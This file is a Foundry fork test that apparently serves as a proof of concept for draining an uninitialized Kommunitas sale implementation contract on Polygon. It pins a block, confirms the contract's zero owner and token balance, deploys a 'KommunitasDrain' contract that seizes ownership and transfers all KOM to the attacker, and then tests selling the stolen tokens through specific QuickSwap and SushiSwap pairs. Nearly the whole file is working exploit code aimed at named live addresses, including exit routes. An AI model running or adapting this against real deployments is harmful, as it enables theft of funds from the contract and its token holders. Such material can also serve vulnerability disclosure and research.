// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import "forge-std/Test.sol";
import {KommunitasDrain} from "../src/KommunitasDrain.sol";

interface IERC20T {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface ISaleT {
    function owner() external view returns (address);
    function factory() external view returns (address);
    function paused() external view returns (bool);
}

interface IPairT {
    function getReserves() external view returns (uint112, uint112, uint32);
    function token0() external view returns (address);
    function token1() external view returns (address);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

/// @notice Fresh-pin live state + fork proof for EX-369 (Polygon PoS, chain id 137).
///         Run with:
///         forge test --fork-url "$POLYGON_RPC_URL" --fork-block-number 99932000 -vvv
contract KommunitasLiveTest is Test {
    address constant SALE_IMPL = 0x3cD886be588685484528cbF6494729922E4e89c6;
    address constant KOM = 0xC004e2318722EA2b15499D6375905d75Ee5390B8;
    bytes32 constant EXPECTED_CODEHASH =
        0x8b50ebca9af29cd824bb494fb782ee265d3a7960ce29efecb3616bef4d6fdcce;
    uint256 constant PIN = 99932000;
    uint256 constant EXPECTED_BAL = 3_045_866_564_380;

    address constant QUICK_KOM_WPOL = 0xe0a1fD98E9d151BABce27FA169Ae5D0fF180F1a4;
    address constant QUICK_KOM_QUICK = 0x082b58350a04D8D38b4BCaE003BB1191b9aae565;
    address constant QUICK_KOM_USDC = 0xC4EAe214875eD6d23b482FDF85B1b1c5eCA6DdB5;
    address constant SUSHI_KOM_WPOL = 0xcE955D4e7AA7228a12DFF628Ad620820F3b405C8;

    IERC20T constant kom = IERC20T(KOM);

    function setUp() public {
        require(block.number == PIN, "fork block != 99932000");
    }

    function test_live_state_at_fresh_pin() public view {
        assertEq(block.chainid, 137, "chain id");
        assertEq(keccak256(SALE_IMPL.code), EXPECTED_CODEHASH, "codehash");
        assertEq(ISaleT(SALE_IMPL).owner(), address(0), "owner");
        assertEq(ISaleT(SALE_IMPL).factory(), address(0), "factory");
        assertEq(ISaleT(SALE_IMPL).paused(), false, "paused");
        assertEq(kom.balanceOf(SALE_IMPL), EXPECTED_BAL, "KOM balance");
        assertEq(vm.load(SALE_IMPL, bytes32(0)), bytes32(0), "initialized storage slot 0");
    }

    function test_atomic_drain_at_pin() public {
        uint256 beforeBal = kom.balanceOf(SALE_IMPL);
        KommunitasDrain drain = new KommunitasDrain();
        assertEq(drain.attacker(), address(this), "attacker");
        assertEq(kom.balanceOf(SALE_IMPL), 0, "impl balance after");
        assertEq(kom.balanceOf(address(this)), beforeBal, "attacker balance after");
        assertEq(ISaleT(SALE_IMPL).owner(), drain.fakeFactory(), "owner set to fake factory");
        assertEq(ISaleT(SALE_IMPL).factory(), drain.fakeFactory(), "factory set to fake factory");

        // A second attacker cannot re-initialize the same implementation.
        vm.expectRevert();
        new KommunitasDrain();
    }

    function _sellToPair(address pair, uint256 amountIn) internal returns (uint256 amountOut) {
        address t0 = IPairT(pair).token0();
        address t1 = IPairT(pair).token1();
        require(t0 == KOM || t1 == KOM, "pair lacks KOM");
        require(kom.transfer(pair, amountIn), "transfer");
        (uint112 r0, uint112 r1, ) = IPairT(pair).getReserves();
        uint256 amountInWithFee = amountIn * 997;
        if (t0 == KOM) {
            // KOM is token0: sell token0 -> receive token1
            uint256 amountOut1 = (amountInWithFee * uint256(r1)) /
                (uint256(r0) * 1000 + amountInWithFee);
            IPairT(pair).swap(0, amountOut1, address(this), "");
            amountOut = amountOut1;
        } else {
            // KOM is token1: sell token1 -> receive token0
            uint256 amountOut0 = (amountInWithFee * uint256(r0)) /
                (uint256(r1) * 1000 + amountInWithFee);
            IPairT(pair).swap(amountOut0, 0, address(this), "");
            amountOut = amountOut0;
        }
    }

    function test_polygon_quickswap_wpol_exit() public {
        new KommunitasDrain();
        uint256 out = _sellToPair(QUICK_KOM_WPOL, EXPECTED_BAL);
        emit log_named_uint("quickswap_kom_wpol_out_wpol_wei", out);
        assertGt(out, 0, "zero WPOL out");
    }

    function test_polygon_quickswap_usdc_exit() public {
        new KommunitasDrain();
        uint256 out = _sellToPair(QUICK_KOM_USDC, EXPECTED_BAL);
        emit log_named_uint("quickswap_kom_usdc_out_usdc_raw6", out);
        assertGt(out, 0, "zero USDC out");
    }

    function test_polygon_sushi_wpol_exit() public {
        new KommunitasDrain();
        uint256 out = _sellToPair(SUSHI_KOM_WPOL, EXPECTED_BAL);
        emit log_named_uint("sushi_kom_wpol_out_wpol_wei", out);
        assertGt(out, 0, "zero WPOL out");
    }
}
